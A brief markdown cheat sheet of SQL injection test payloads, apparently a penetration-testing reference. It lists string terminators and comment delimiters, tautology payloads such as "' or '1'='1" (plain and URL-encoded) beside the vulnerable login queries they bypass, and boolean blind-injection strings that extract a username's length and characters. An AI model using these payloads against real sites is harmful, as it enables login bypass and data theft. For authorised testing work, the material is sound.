##Payload to test SQL Injection conditions
```
' or "       - used in SQL as string terminator   
;            - used to end a SQL statement
-- or /**/  - comment delimiters
'AND' or 'OR' - SQL keywords to modify a query
```
## Select query testing 
```
'%20or%20'1'%20=%20'1     --' or '1' = '1  - e.g.:SELECT * FROM Users WHERE Username='$username' AND Password='$password'
'%20or%20'1'%20=%20'1'))/*  -' or '1' = '1'))/* -e.g.: SELECT * FROM Users WHERE ((Username='$username')  
```

## Boolean Exploitation Technique
```
' AND ASCII(SUBSTRING(username,1,1))=97 AND '1'='1 
' AND LENGTH(username)=N AND '1' = '1 
```

